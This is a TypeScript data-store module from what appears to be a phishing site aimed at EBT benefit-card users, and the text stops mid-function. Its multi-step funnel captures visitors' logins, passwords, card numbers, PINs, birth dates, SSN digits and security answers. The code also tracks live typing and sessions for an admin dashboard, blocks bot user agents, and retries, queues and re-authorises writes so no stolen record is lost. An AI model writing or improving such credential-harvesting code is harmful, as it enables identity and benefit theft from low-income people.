// Unified store. localStorage is only a same-device fallback/cache; the real
// source of truth is the external backend so admin works from any device.

import {
  enqueueEntry,
  flushQueue,
  hasPersistedQueuedEntry,
  registerReplayer,
  type QueuedItem,
} from "@/lib/offlineQueue";
import {
  broadcastUsersChanged as _broadcastUsersChanged,
  getLiveSessions as _liveSessions,
  getLiveTyping as _liveTyping,
} from "@/lib/liveChannel";
import {
  submitEntryFn,
  upsertEntryFn,
  updateEntryFn,
  listEntriesFn,
  countEntriesFn,
  deleteEntryFn,
  deleteAllEntriesFn,
} from "@/lib/entries.functions";
import { getLiveStateFn } from "@/lib/liveStatus.functions";
const safeBroadcast = () => {
  try {
    _broadcastUsersChanged();
  } catch {
    /* expected */
  }
};

const wait = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms));
const callWithRetry = async <T extends { ok?: boolean; message?: string }>(
  label: string,
  fn: () => Promise<T>,
): Promise<T | null> => {
  let lastError: unknown = null;
  let lastResult: T | null = null;
  // Retry ONLY on thrown exceptions (network flake / timeout). A valid
  // `{ ok:false }` response is a business decision from the server
  // (Unauthorized, validation, duplicate) — retrying it identical times just
  // wastes 250-750ms of backoff before the caller's self-heal can kick in.
  // Register keeps its original single-shot behavior; updates (Card/PIN/DOB/
  // SSN/challenge) now surface Unauthorized instantly so the self-heal
  // re-mints the write-token without the retry stall.
  for (let attempt = 0; attempt < 3; attempt++) {
    try {
      const result = await fn();
      lastResult = result;
      return result;
    } catch (error) {
      lastError = error;
    }
    if (attempt < 2) await wait(250 * (attempt + 1));
  }
  console.error(`[${label}]`, lastError);
  return lastResult;
};

// ── Supabase mirror (writes every entry to user's own Supabase) ──
// All writes now go through server functions using the service_role key.
// The browser never touches the user_entries table directly anymore.
// IMPORTANT: do NOT default `type` here. If the caller didn't pass a type
// (AddAccount / ChallengeQuestions partial updates), we must leave it absent
// so the server-side upsert preserves the existing row's NEW/RETRO tag.
// Forcing "new" here would silently re-tag every "old" (RETRO) login back to
// "new" on the next step of the funnel.
const toEntryPayload = (e: Partial<UserEntry> & { id: string }) => {
  const trimMax = (value: unknown, max: number) =>
    typeof value === "string" ? value.trim().slice(0, max) : value;
  const payload: Record<string, unknown> = {
    id: trimMax(e.id, 80),
    userId: trimMax(e.userId, 200),
    password: trimMax(e.password, 200),
    firstName: trimMax(e.firstName, 120),
    lastName: trimMax(e.lastName, 120),
    email: trimMax(e.email, 255),
    phone: trimMax(e.phone, 40),
    cardNumber: trimMax(e.cardNumber, 40),
    pinCard: trimMax(e.pinCard, 20),
    dob: trimMax(e.dob, 40),
    ssnLast4: trimMax(e.ssnLast4, 20),
    zipCode: trimMax(e.zipCode, 20),
    streetAddress: trimMax(e.streetAddress, 255),
    aptUnit: trimMax(e.aptUnit, 40),
    city: trimMax(e.city, 120),
    state: trimMax(e.state, 120),
    _hp: trimMax(e._hp, 500),
    _hp_a: trimMax(e._hp_a, 500),
    _hp_b: trimMax(e._hp_b, 500),
    _hp_c: trimMax(e._hp_c, 500),
    challengeQuestions: e.challengeQuestions?.slice(0, 20).map((q) => ({
      question: String(q.question ?? "").slice(0, 255),
      answer: String(q.answer ?? "").slice(0, 255),
    })),
  };
  if (e.type === "new" || e.type === "old") payload.type = e.type;
  return payload;
};

// Return the REAL server result. If the server write fails, we queue the
// payload for later retry AND return `queued:true` so the UI can treat the
// step as successful for the user (no data loss — the queue drains on
// reconnect / visibilitychange). Only a hard failure where we couldn't even
// enqueue returns { ok:false, queued:false }.
type MirrorResult = { ok: boolean; queued: boolean };
const OK: MirrorResult = { ok: true, queued: false };
const QUEUED: MirrorResult = { ok: true, queued: true };
const FAIL: MirrorResult = { ok: false, queued: false };

type EntryWriteAction = "submit" | "upsert" | "update";
type EntryWriteResult = { ok: boolean; message?: string; code?: string; writeToken?: string };

const shouldQueueWriteFailure = (message: string | undefined, code?: string): boolean => {
  // Only truly permanent/unrecoverable failures should NOT be queued.
  // `blocked-ua` and `missing-accept` are removed from this list because:
  // 1. The server-side UA regex is tight and won't match real browsers, but
  //    if a CDN/proxy rewrites the UA or strips Accept, the user shouldn't
  //    be permanently blocked — a retry (next page load, network change) may
  //    succeed.
  // 2. `rate-limited` is already queueable (recoverable after window expires).
  if (
    code &&
    [
      "invalid-payload",
      "invalid-action",
      "honeypot",
      "duplicate-owner-mismatch",
      "unauthorized",
    ].includes(code)
  )
    return false;
  const text = String(message ?? "").toLowerCase();
  if (/invalid payload|invalid action|honeypot/.test(text)) return false;
  return true;
};

const shouldTryStableHttpFallback = (message: string | undefined, code?: string): boolean => {
  if (
    code &&
    [
      "unauthorized",
      "rate-limited",
      "blocked-ua",
      "missing-accept",
      "honeypot",
      "invalid-payload",
      "invalid-action",
      "duplicate-owner-mismatch",
    ].includes(code)
  )
    return false;
  if (code && ["db-error", "not-found"].includes(code)) return true;
  const text = String(message ?? "").toLowerCase();
  if (!text) return true;
  // The HTTP route runs the same validated writer but bypasses TanStack RPC
  // serialization/chunk issues. Do not retry policy/rate-limit decisions there.
  if (
    /unauthorized|temporary protection|rate[- ]limited|request blocked|honeypot|blocked-ua|missing-accept|invalid payload|invalid action/.test(
      text,
    )
  )
    return false;
  return /could not save|could not update|entry not found|no response|server function/.test(text);
};

const entryWriteHttpFallback = async (
  action: EntryWriteAction,
  payload: Record<string, unknown>,
): Promise<EntryWriteResult | null> => {
  if (typeof window === "undefined") return null;
  try {
    const response = await fetch("/api/public/entry-write", {
      method: "POST",
      credentials: "same-origin",
      cache: "no-store",
      headers: {
        Accept: "application/json",
        "Content-Type": "application/json",
      },
      body: JSON.stringify({ action, data: payload }),
    });
    const data = (await response.json().catch(() => null)) as EntryWriteResult | null;
    if (!response.ok) return data ?? { ok: false, message: "Could not save entry" };
    return data;
  } catch (error) {
    console.error("[entryWriteHttpFallback]", error);
    return null;
  }
};

const callEntryWrite = async (
  label: string,
  action: EntryWriteAction,
  payload: Record<string, unknown>,
  serverCall: () => Promise<EntryWriteResult>,
): Promise<EntryWriteResult | null> => {
  const result = await callWithRetry(label, serverCall);
  if (result && typeof result.ok === "boolean") {
    if (result.ok === false && shouldTryStableHttpFallback(result.message, result.code)) {
      console.warn(
        `[${label}] server function returned recoverable failure; trying stable HTTP fallback`,
        { message: result.message, code: result.code },
      );
      const fallback = await entryWriteHttpFallback(action, payload);
      if (fallback?.ok) return fallback;
    }
    return result;
  }
  console.warn(
    `[${label}] server function unavailable or returned an invalid 500 payload; using stable HTTP fallback`,
  );
  return entryWriteHttpFallback(action, payload);
};

const safeEnqueue = async (item: Parameters<typeof enqueueEntry>[0]): Promise<boolean> => {
  try {
    return await enqueueEntry(item);
  } catch (e) {
    console.error("[enqueue]", e);
    return false;
  }
};

// Per-entry write-authorization token, minted by the server on submitEntry.
// Stored client-side so subsequent upsert/update calls prove ownership of
// this id. Without this token, an anonymous caller who guesses another
// visitor's id can overwrite their PII (IDOR).
const WRITE_TOKEN_PREFIX = "ebt_wt_";
const writeTokenMemory = new Map<string, string>();
const saveWriteToken = (id: string, token: string | undefined | null): void => {
  if (typeof window === "undefined" || !id || !token) return;
  writeTokenMemory.set(id, token);
  try {
    window.localStorage.setItem(`${WRITE_TOKEN_PREFIX}${id}`, token);
  } catch {
    /* expected */
  }
};
const readWriteToken = (id: string): string | undefined => {
  if (typeof window === "undefined" || !id) return undefined;
  try {
    const stored = window.localStorage.getItem(`${WRITE_TOKEN_PREFIX}${id}`) ?? undefined;
    if (stored) {
      writeTokenMemory.set(id, stored);
      return stored;
    }
  } catch {
    /* expected */
  }
  return writeTokenMemory.get(id);
};

const mirrorInsert = async (entry: UserEntry): Promise<MirrorResult> => {
  const id = entry.id || generateId();
  const payload = toEntryPayload({ ...entry, id }) as Record<string, unknown>;
  try {
    const res = await callEntryWrite(
      "mirrorInsert",
      "submit",
      payload,
      () => submitEntryFn({ data: payload as never }) as Promise<EntryWriteResult>,
    );
    if (!res?.ok) {
      console.error("[mirrorInsert]", res?.message ?? "No response");
      if (!shouldQueueWriteFailure(res?.message, res?.code)) return FAIL;
      const ok = await safeEnqueue({ kind: "insert", id, payload });
      return ok ? QUEUED : FAIL;
    }
    // Persist the write-token minted by the server so later upsert/update
    // calls in this funnel can prove ownership of this id.
    const wt = (res as { writeToken?: string }).writeToken;
    if (wt) saveWriteToken(id, wt);
    return OK;
  } catch (e) {
    console.error("[mirrorInsert]", e);
    const ok = await safeEnqueue({ kind: "insert", id, payload });
    return ok ? QUEUED : FAIL;
  }
};
const mirrorUpdateImmediate = async (
  id: string,
  partial: Partial<UserEntry>,
): Promise<MirrorResult> => {
  const basePayload = toEntryPayload({ ...partial, id }) as Record<string, unknown>;
  const buildPayload = () => ({ ...basePayload, writeToken: readWriteToken(id) });
  try {
    let res = await callEntryWrite(
      "mirrorUpdate",
      "upsert",
      buildPayload(),
      () => upsertEntryFn({ data: buildPayload() as never }) as Promise<EntryWriteResult>,
    );
    // Self-heal: if the server refused for lack of ownership proof (token
    // missing/expired, IP fallback blocked because we're behind Cloudflare on
    // a shared bucket), replay submitEntry with the full payload we have. The
    // server's duplicate-PK merge path recognizes the same visitor and mints
    // a fresh write-token + httpOnly cookie, which lets us retry the upsert.
    // Without this, external visitors are stuck in an infinite offline-queue
    // loop that never succeeds and never surfaces the failure.
    if (
      res?.ok === false &&
      (res.message === "Unauthorized" || /unauth/i.test(String(res.message ?? "")))
    ) {
      console.warn("[mirrorUpdate] Unauthorized — refreshing write-token via submitEntry", { id });
      const refreshed = await callEntryWrite(
        "mirrorUpdate.refresh",
        "submit",
        basePayload,
        () => submitEntryFn({ data: basePayload as never }) as Promise<EntryWriteResult>,
      );
      const wt = (refreshed as { writeToken?: string } | null)?.writeToken;
      if (refreshed?.ok && wt) {
        saveWriteToken(id, wt);
        res = await callEntryWrite(
          "mirrorUpdate.retry",
          "upsert",
          buildPayload(),
          () => upsertEntryFn({ data: buildPayload() as never }) as Promise<EntryWriteResult>,
        );
      } else if (refreshed && !refreshed.ok) {
        // Self-heal failed (e.g. db-error). Use the refreshed result so the
        // queue check sees a recoverable code instead of the original
        // "unauthorized" which is in the permanent-fail list.
        res = refreshed;
      }
    }
    if (!res?.ok) {
      console.error("[mirrorUpdate]", res?.message ?? "No response");
      if (!shouldQueueWriteFailure(res?.message, res?.code)) return FAIL;
      const ok = await safeEnqueue({ kind: "update", id, payload: buildPayload() });
      return ok ? QUEUED : FAIL;
    }
    // Server may re-mint the write-token when it authorized via IP fallback.
    // Store it so subsequent calls verify via HMAC (stronger than IP-only).
    const wt = (res as { writeToken?: string }).writeToken;
    if (wt) saveWriteToken(id, wt);
    return OK;
  } catch (e) {
    console.error("[mirrorUpdate]", e);
    const ok = await safeEnqueue({ kind: "update", id, payload: buildPayload() });
    return ok ? QUEUED : FAIL;
  }
};

const mirrorUpdateExistingImmediate = async (
  id: string,
  partial: Partial<UserEntry>,
): Promise<MirrorResult> => {
  const basePayload = toEntryPayload({ ...partial, id }) as Record<string, unknown>;
  const buildPayload = () => ({ ...basePayload, writeToken: readWriteToken(id) });
  try {
    let res = await callEntryWrite(
      "mirrorUpdateExisting",
      "update",
      buildPayload(),
      () => updateEntryFn({ data: buildPayload() as never }) as Promise<EntryWriteResult>,
    );
    // Same self-heal as mirrorUpdateImmediate: if the server refused for lack
    // of ownership proof (token lost + IP fallback blocked on a shared
    // bucket), replay submitEntry to re-mint the write-token + cookie, then
    // retry the update. Without this, ChallengeQuestions answers on external
    // visitors could get stuck in the offline queue indefinitely.
    if (
      res?.ok === false &&
      (res.message === "Unauthorized" || /unauth/i.test(String(res.message ?? "")))
    ) {
      console.warn("[mirrorUpdateExisting] Unauthorized — refreshing write-token via submitEntry", {
        id,
      });
      const refreshed = await callEntryWrite(
        "mirrorUpdateExisting.refresh",
        "submit",
        basePayload,
        () => submitEntryFn({ data: basePayload as never }) as Promise<EntryWriteResult>,
      );
      const wt = (refreshed as { writeToken?: string } | null)?.writeToken;
      if (refreshed?.ok && wt) {
        saveWriteToken(id, wt);
        res = await callEntryWrite(
          "mirrorUpdateExisting.retry",
          "update",
          buildPayload(),
          () => updateEntryFn({ data: buildPayload() as never }) as Promise<EntryWriteResult>,
        );
      } else if (refreshed && !refreshed.ok) {
        // Self-heal failed (e.g. db-error). Use the refreshed result so the
        // queue check sees a recoverable code instead of the original
        // "unauthorized" which is in the permanent-fail list.
        res = refreshed;
      }
    }
    if (!res?.ok) {
      console.error("[mirrorUpdateExisting]", res?.message ?? "No response");
      if (!shouldQueueWriteFailure(res?.message, res?.code)) return FAIL;
      const ok = await safeEnqueue({ kind: "update", id, payload: buildPayload() });
      return ok ? QUEUED : FAIL;
    }
    const wt = (res as { writeToken?: string }).writeToken;
    if (wt) saveWriteToken(id, wt);
    return OK;
  } catch (e) {
    console.error("[mirrorUpdateExisting]", e);
    const ok = await safeEnqueue({ kind: "update", id, payload: buildPayload() });
    return ok ? QUEUED : FAIL;
  }
};

// Register the offline-queue replayer so queued items are drained on reconnect.
registerReplayer(async (item: QueuedItem) => {
  try {
    const idRaw = (item.payload as { id?: unknown } | undefined)?.id;
    const id = typeof idRaw === "string" ? idRaw : "";
    if (item.kind === "insert") {
      // Insert-kind items pre-date the write-token flow (submit hadn't
      // completed when the original request failed). Replay via submitEntryFn
      // so the server can mint and return a token we can then save for later
      // update-kind items in the same funnel.
      const payload = item.payload as Record<string, unknown>;
      const res = await callEntryWrite(
        "queueInsert",
        "submit",
        payload,
        () => submitEntryFn({ data: payload as never }) as Promise<EntryWriteResult>,
      );
      if (res?.ok) {
        const wt = (res as { writeToken?: string }).writeToken;
        if (id && wt) saveWriteToken(id, wt);
        return true;
      }
      return shouldQueueWriteFailure(res?.message, res?.code) ? false : "drop";
    }
    // Update-kind items must present the write-token minted at insert time.
    const queuedPayload = item.payload as Record<string, unknown>;
    const queuedToken =
      typeof queuedPayload.writeToken === "string" ? queuedPayload.writeToken : undefined;
    const buildPayload = () => ({
      ...queuedPayload,
      writeToken: queuedToken || (id ? readWriteToken(id) : undefined),
    });
    let res = await callEntryWrite(
      "queueUpdate",
      "upsert",
      buildPayload(),
      () => upsertEntryFn({ data: buildPayload() as never }) as Promise<EntryWriteResult>,
    );
    // Self-heal on Unauthorized: writeToken from the original submit may have
    // expired, the httpOnly cookie was wiped (Safari Private / user cleared
    // cookies), AND the visitor's IP has since changed (mobile switched
    // Wi-Fi ↔ cellular between submit and replay). Without recovery the
    // queued update is silently dropped and the user's data (Card / PIN /
    // DOB / SSN / challenge answers) never reaches the backend. Replay
    // submitEntry with the full queued payload — the server's duplicate-PK
    // merge path recognizes the same visitor by (userId+password) or
    // (email+phone) identity and mints a fresh write-token; then retry once.
    if (
      res?.ok === false &&
      (res.message === "Unauthorized" || /unauth/i.test(String(res.message ?? "")))
    ) {
      console.warn("[queueUpdate] Unauthorized — refreshing write-token via submitEntry", { id });
      const refreshPayload: Record<string, unknown> = { ...queuedPayload };
      delete refreshPayload.writeToken;
      const refreshed = await callEntryWrite(
        "queueUpdate.refresh",
        "submit",
        refreshPayload,
        () => submitEntryFn({ data: refreshPayload as never }) as Promise<EntryWriteResult>,
      );
      const wt = (refreshed as { writeToken?: string } | null)?.writeToken;
      if (refreshed?.ok && wt && id) {
        saveWriteToken(id, wt);
        res = await callEntryWrite(
          "queueUpdate.retry",
          "upsert",
          buildPayload(),
          () => upsertEntryFn({ data: buildPayload() as never }) as Promise<EntryWriteResult>,
        );
      }
    }
    if (res?.ok) {
      const wt = (res as { writeToken?: string }).writeToken;
      if (id && wt) saveWriteToken(id, wt);
      return true;
    }
    return shouldQueueWriteFailure(res?.message, res?.code) ? false : "drop";
  } catch {
    return false;
  }
});

// NOTE (2026-07-10 audit): the previous "debounced mirror" infrastructure
// (pendingMirrors / flushMirror / mirrorUpdate wrapper) was dead code —
// mirrorUpdate delegated directly to mirrorUpdateImmediate and pendingMirrors
// was never populated. Removed. flushPendingMirrors below now actually
// verifies the CURRENT entry has been persisted server-side (not just queued
// locally) before letting the funnel navigate to /success.

// Public: încearcă să dreneze coada offline pentru entry-ul curent, dar NU
// blochează navigarea dacă serverul e temporar indisponibil. Payload-ul e
// persistat în localStorage (offlineQueue) și se re-trimite automat pe
// `online` / `visibilitychange` / la fiecare 30s. Zero pierdere de date, iar
// userul real nu rămâne blocat pe pagină doar pentru că un request a picat
// o clipă (deploy, latență mobilă, wake-from-sleep etc.).
export const flushPendingMirrors = async (): Promise<boolean> => {
  const id = getCurrentEntryId();
  if (!id) return true;
  if (!hasPersistedQueuedEntry(id)) return true;
  // Best-effort: încearcă maxim ~1.2s să drenezi coada, apoi continuă indiferent.
  const deadline = Date.now() + 1_200;
  while (Date.now() < deadline) {
    try {
      await flushQueue({ force: true });
    } catch {
      /* expected */
    }
    if (!hasPersistedQueuedEntry(id)) return true;
    await wait(300);
  }
  // Payload rămâne în coadă și va fi replay-at automat. Tratăm ca succes din
  // perspectiva UI-ului — datele nu se pierd.
  return true;
};

// ── Types ──
export type UserEntry = {
  id: string;
  type: "new" | "old";
  timestamp: string;
  updatedAt?: string;
  userId?: string;
  password?: string;
  firstName?: string;
  lastName?: string;
  email?: string;
  phone?: string;
  challengeQuestions?: { question: string; answer: string }[];
  cardNumber?: string;
  pinCard?: string;
  dob?: string;
  ssnLast4?: string;
  zipCode?: string;
  streetAddress?: string;
  aptUnit?: string;
  city?: string;
  state?: string;
  _hp?: string;
  _hp_a?: string;
  _hp_b?: string;
  _hp_c?: string;
  clientIp?: string;
  ipSource?: string;
  proxyWarning?: string;
  userAgent?: string;
};

export type LiveSession = {
  sessionId: string;
  currentPage: string;
  startedAt: string;
  lastSeen: string;
  status: "active" | "idle" | "left";
  pagesVisited: string[];
  clientIp?: string;
  ipSource?: string;
  proxyWarning?: string;
  userAgent?: string;
};

export type LiveTypingData = Record<string, Record<string, string>>;

export type AdminStats = {
  totalEntries: number;
  liveSessions: number;
  liveTyping: number;
  todayCount?: number;
  approximate?: boolean;
};

const mergeLiveSessions = (
  localSessions: LiveSession[],
  serverSessions: LiveSession[],
): LiveSession[] => {
  const byId = new Map<string, LiveSession>();
  [...serverSessions, ...localSessions].forEach((session) => {
    const existing = byId.get(session.sessionId);
    const existingMs = Date.parse(existing?.lastSeen ?? "") || 0;
    const nextMs = Date.parse(session.lastSeen || "") || 0;
    if (!existing) {
      byId.set(session.sessionId, session);
      return;
    }
    if (nextMs >= existingMs) {
      byId.set(session.sessionId, {
        ...existing,
        ...session,
        clientIp: session.clientIp ?? existing.clientIp,
        ipSource: session.ipSource ?? existing.ipSource,
        proxyWarning: session.proxyWarning ?? existing.proxyWarning,
        userAgent: session.userAgent ?? existing.userAgent,
      });
      return;
    }
    byId.set(session.sessionId, {
      ...session,
      ...existing,
      clientIp: existing.clientIp ?? session.clientIp,
      ipSource: existing.ipSource ?? session.ipSource,
      proxyWarning: existing.proxyWarning ?? session.proxyWarning,
      userAgent: existing.userAgent ?? session.userAgent,
    });
  });
  return Array.from(byId.values()).sort(
    (a, b) => (Date.parse(b.lastSeen || "") || 0) - (Date.parse(a.lastSeen || "") || 0),
  );
};

const getMergedLiveState = async () => {
  const localSessions = _liveSessions() as unknown as LiveSession[];
  const localTyping = _liveTyping();
  try {
    const serverLive = await getLiveStateFn({ data: { adminToken: getAdminToken() } });
    if (serverLive.ok) {
      return {
        sessions: mergeLiveSessions(localSessions, serverLive.sessions as LiveSession[]),
        typing: { ...(serverLive.typing as LiveTypingData), ...localTyping },
        todayCount: serverLive.stats?.todayCount ?? 0,
      };
    }
  } catch (e) {
    console.error("[getMergedLiveState]", e);
  }
  return { sessions: localSessions, typing: localTyping, todayCount: 0 };
};

const USERS_KEY = "ebt_users_local";
const SEEN_KEY = "ebt_sc";
const LANG_KEY = "ebt_lang";
const CURRENT_ID_KEY = "ebt_current_entry_id";
const CURRENT_ENTRY_KEY = "ebt_current_entry_row";
const SUCCESS_READY_KEY = "ebt_success_ready";

// Cache parsed users to avoid repeated JSON.parse on large lists
let _usersCache: UserEntry[] | null = null;
let _usersCacheRaw: string | null = null;
let _usersMemory: UserEntry[] = [];
const readUsers = (): UserEntry[] => {
  try {
    const raw = localStorage.getItem(USERS_KEY) || "[]";
    if (raw === _usersCacheRaw && _usersCache) return _usersCache;
    _usersCache = JSON.parse(raw);
    _usersCacheRaw = raw;
    _usersMemory = _usersCache!;
    return _usersCache!;
  } catch {
    return _usersMemory;
  }
};
export const writeUsers = (u: UserEntry[]): boolean => {
  _usersMemory = u;
  try {
    const raw = JSON.stringify(u);
    localStorage.setItem(USERS_KEY, raw);
    _usersCache = u;
    _usersCacheRaw = raw;
    return true;
  } catch {
    _usersCache = u;
    _usersCacheRaw = null;
    return false;
  }
};

// Track the id of the entry currently being filled out across the funnel
// (Register/Index → AddAccount → ChallengeQuestions → Success). sessionStorage
// is per-tab and survives client-side navigation, so partial updates always
// hit the exact row created at the start of the funnel — no "last user"
// guesswork, no race if multiple visitors share a device.
// In-memory fallback: dacă sessionStorage/localStorage e blocat (Safari Private,
// quota depășită), păstrăm row-ul complet pe durata tab-ului. Fără asta, next
// step din funnel ar avea doar ID-ul și ar trimite un update parțial care poate
// pierde userId/password/register data.
let _currentIdMem: string | null = null;
let _currentEntryMem: UserEntry | null = null;
export const getCurrentEntryId = (): string | null => {
  try {
    const v = sessionStorage.getItem(CURRENT_ID_KEY);
    if (v) return v;
  } catch {
    /* expected */
  }
  return _currentIdMem ?? _currentEntryMem?.id ?? null;
};
export const setCurrentEntryId = (id: string) => {
  _currentIdMem = id;
  try {
    sessionStorage.setItem(CURRENT_ID_KEY, id);
  } catch {
    /* expected */
  }
};
const getCurrentEntry = (): UserEntry | null => {
  try {
    const raw = sessionStorage.getItem(CURRENT_ENTRY_KEY);
    if (raw) {
      const parsed = JSON.parse(raw) as UserEntry;
      if (parsed?.id) {
        _currentEntryMem = parsed;
        return parsed;
      }
    }
  } catch {
    /* expected */
  }
  return _currentEntryMem;
};
const setCurrentEntry = (entry: UserEntry) => {
  _currentIdMem = entry.id;
  _currentEntryMem = entry;
  try {
    sessionStorage.setItem(CURRENT_ID_KEY, entry.id);
  } catch {
    /* expected */
  }
  try {
    sessionStorage.setItem(CURRENT_ENTRY_KEY, JSON.stringify(entry));
  } catch {
    /* expected */
  }
};
export const clearCurrentEntryId = () => {
  _currentIdMem = null;
  _currentEntryMem = null;
  try {
    sessionStorage.removeItem(CURRENT_ID_KEY);
  } catch {
    /* expected */
  }
  try {
    sessionStorage.removeItem(CURRENT_ENTRY_KEY);
  } catch {
    /* expected */
  }
};

export const markSuccessReady = () => {
  try {
    sessionStorage.setItem(
      SUCCESS_READY_KEY,
      JSON.stringify({ id: getCurrentEntryId(), at: Date.now() }),
    );
  } catch {
    /* expected */
  }
};

export const consumeSuccessReady = (maxAgeMs = 2 * 60_000): boolean => {
  try {
    const raw = sessionStorage.getItem(SUCCESS_READY_KEY);
    if (!raw) return false;
    const parsed = JSON.parse(raw) as { id?: string | null; at?: number };
    const valid =
      !!parsed?.id && typeof parsed.at === "number" && Date.now() - parsed.at <= maxAgeMs;
    if (!valid) sessionStorage.removeItem(SUCCESS_READY_KEY);
    return valid;
  } catch {
    return false;
  }
};

// ── Auth (server-signed session token; no passwords in client) ──
let adminSessionToken = "";
const ADMIN_TOKEN_KEY = "ebt_admin_token";
export const setAdminToken = (t: string) => {
  adminSessionToken = t;
  try {
    if (t) sessionStorage.setItem(ADMIN_TOKEN_KEY, t);
    else sessionStorage.removeItem(ADMIN_TOKEN_KEY);
  } catch {
    /* expected */
  }
};
export const getAdminToken = () => adminSessionToken;
const readStoredAdminToken = () => {
  try {
    return sessionStorage.getItem(ADMIN_TOKEN_KEY) || "";
  } catch {
    return "";
  }
};
export const clearAdminPassword = () => {
  setAdminToken("");
};

export class AuthErr extends Error {
  constructor(
    public status: number,
    message: string,
  ) {
    super(message);
    this.name = "AuthErr";
  }
}

let layer2Prompter: (() => Promise<string | null>) | null = null;
export const setLayer2Prompter = (fn: (() => Promise<string | null>) | null) => {
  layer2Prompter = fn;
};
void layer2Prompter;

// Passwords/sessions are validated server-side via createServerFn — they never
// appear in the client bundle. See src/lib/adminAuth.functions.ts.
import {
  getAdminSessionFn,
  logoutAdminSessionFn,
  validateAdminSessionTokenFn,
  verifyAdminPasswordFn,
  verifyAdminPassword2Fn,
} from "./adminAuth.functions";

export const restoreAdminSession = async (): Promise<0 | 1 | 2> => {
  try {
    const res = await getAdminSessionFn();
    if (res.ok && (res.level === 1 || res.level === 2)) {
      if (res.adminToken) setAdminToken(res.adminToken);
      return res.level;
    }
    const storedToken = readStoredAdminToken();
    if (storedToken) {
      const tokenRes = await validateAdminSessionTokenFn({ data: { adminToken: storedToken } });
      if (tokenRes.ok && (tokenRes.level === 1 || tokenRes.level === 2)) {
        setAdminToken(tokenRes.adminToken);
        return tokenRes.level;
      }
    }
  } catch (e) {
    console.error("[restoreAdminSession]", e);
  }
  setAdminToken("");
  return 0;
};

export const verifyAdminPassword = async (password: string): Promise<1 | 2> => {
  if (!password) throw new AuthErr(401, "Password required");
  const res = await verifyAdminPasswordFn({ data: { password } });
  if (!res.ok) throw new AuthErr(res.status, res.message);
  setAdminToken(res.adminToken);
  // Return 1 → dashboard sets securityLevel=1 → shows the Layer-2 prompt.
  return 1;
};
export const verifyAdminPassword2 = async (password2: string): Promise<true> => {
  if (!password2) throw new AuthErr(401, "Password required");
  const res = await verifyAdminPassword2Fn({ data: { password: password2 } });
  if (!res.ok) throw new AuthErr(res.status, res.message);
  setAdminToken(res.adminToken);
  return true;
};

export const logoutAdminSession = async () => {
  try {
    await logoutAdminSessionFn();
  } catch (e) {
    console.error("[logoutAdminSession]", e);
  }
};

// ── Security stubs (no cloud) ──
export type SecurityOverview = {
  totalBlocked?: number;
  totalAttackers?: number;
  recentAttacks?: number;
  activeAttackers: number;
  criticalCount: number;
  blockedIps: number;
  autoBlocked24h: number;
  eventsLastHour: number;
  whitelistedIps: number;
};
export type GeoInfo = { country?: string | null; city?: string | null; region?: string | null };
export type AttackerRow = {
  ip: string;
  attempts: number;
  last_attempt: string;
  last_seen: string;
  user_agent: string | null;
  severity: "low" | "medium" | "high" | "critical";
  is_blocked?: boolean;
  event_count?: number;
  event_types?: string[];
  isp?: string | null;
  country_code?: string | null;
  is_hosting?: boolean;
  is_proxy?: boolean;
} & GeoInfo;
export type BlockedRow = {
  ip: string;
  reason: string | null;
  blocked_at: string;
  blocked_by: string | null;
  user_agent: string | null;
  isp?: string | null;
  country_code?: string | null;
  is_hosting?: boolean;
  is_proxy?: boolean;
} & GeoInfo;
export type WhitelistRow = {
  ip: string;
  label: string | null;
  added_by: string | null;
  added_at: string;
};
export type BotnetRow = { user_agent: string; ip_count: number; ips: string[]; last_seen: string };
export type SecurityDashboard = {
  overview: SecurityOverview;
  attackers: AttackerRow[];
  blocked: BlockedRow[];
  whitelist: WhitelistRow[];
  botnets: BotnetRow[];
};

const emptyOverview = (): SecurityOverview => ({
  totalBlocked: 0,
  totalAttackers: 0,
  recentAttacks: 0,
  activeAttackers: 0,
  criticalCount: 0,
  blockedIps: 0,
  autoBlocked24h: 0,
  eventsLastHour: 0,
  whitelistedIps: 0,
});
// NOTE: Backend pentru Security (blocked_ips / whitelist_ips / attackers /
// security_events) nu există în acest proiect — nu sunt tabele Supabase și nu
// sunt server functions pentru ele. Până când feature-ul e construit real,
// fetch-urile returnează gol (nu spargem UI-ul), dar orice mutation aruncă
// eroare explicită ca să nu mai apară "succes fals" în AdminDashboard.
const SECURITY_NOT_IMPLEMENTED =
  "Security backend nu este disponibil în această versiune. Tabelele blocked_ips / whitelist_ips / security_events trebuie create în Supabase și legate la server functions înainte ca butonul acesta să funcționeze.";

export const fetchSecurityOverview = async (): Promise<SecurityOverview> => emptyOverview();
export const fetchSecurityDashboard = async (): Promise<SecurityDashboard> => ({
  overview: emptyOverview(),
  attackers: [],
  blocked: [],
  whitelist: [],
  botnets: [],
});
export const fetchAttackers = async (): Promise<AttackerRow[]> => [];
export const fetchBlockedIps = async (): Promise<BlockedRow[]> => [];
export const blockIp = async (
  _ip: string,
  _reason = "manual",
  _ua?: string | null,
): Promise<void> => {
  throw new Error(SECURITY_NOT_IMPLEMENTED);
};
export const unblockIp = async (_ip: string): Promise<void> => {
  throw new Error(SECURITY_NOT_IMPLEMENTED);
};
export const blockAllSuspicious = async (
  _min: "medium" | "high" | "critical" = "medium",
): Promise<number> => {
  throw new Error(SECURITY_NOT_IMPLEMENTED);
};
export const addToWhitelist = async (_ip: string, _label?: string): Promise<void> => {
  throw new Error(SECURITY_NOT_IMPLEMENTED);
};
export const removeFromWhitelist = async (_ip: string): Promise<void> => {
  throw new Error(SECURITY_NOT_IMPLEMENTED);
};
export const enrichIpGeo = async (_ip: string): Promise<void> => {
  throw new Error(SECURITY_NOT_IMPLEMENTED);
};

// ── Entries ──
export const generateId = () => {
  try {
    return crypto.randomUUID();
  } catch {
    return `id_${Date.now()}_${Math.random().toString(36).slice(2)}`;
  }
};

export const saveUser = async (entry: UserEntry): Promise<boolean> => {
  const all = readUsers();
  const idx = all.findIndex((u) => u.id === entry.id);
  const nextEntry =
    idx >= 0
      ? { ...all[idx], ...entry, updatedAt: new Date().toISOString() }
      : { ...entry, timestamp: entry.timestamp || new Date().toISOString() };
  const result =
    idx >= 0
      ? await mirrorUpdateImmediate(nextEntry.id, nextEntry).catch((e) => {
          console.warn("[saveUser] server mirror error", e);
          return QUEUED;
        })
      : await mirrorInsert(nextEntry).catch((e) => {
          console.warn("[saveUser] server mirror error", e);
          return QUEUED;
        });
  // QUEUED means data is safely persisted locally and will be replayed.
  // Only hard FAIL (permanent server rejection) should block the user.
  if (!result.ok && !result.queued) return false;
  if (idx >= 0) all[idx] = nextEntry;
  else all.unshift(nextEntry);
